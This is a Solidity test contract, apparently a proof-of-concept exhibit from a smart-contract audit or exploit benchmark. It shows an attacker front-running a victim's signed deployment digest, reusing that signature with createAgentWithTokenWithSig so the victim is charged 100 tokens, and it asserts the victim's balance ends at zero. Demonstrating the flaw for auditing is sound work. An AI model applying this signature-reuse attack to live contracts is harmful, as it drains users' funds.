// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9117_L10b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xB0B);
        _victim(victim);
        _attacker(attacker);

        // Victim has tokens and approves blueprint (normal setup)
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        // Victim signs a deployment digest (intending a free deployment request)
        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory url = "https://example.com";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attacker front-runs with createAgentWithTokenWithSig, charging victim
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(mockToken), sig);

        // Victim lost tokens
        assertEq(mockToken.balanceOf(victim), 0, "victim not charged");
    }
}
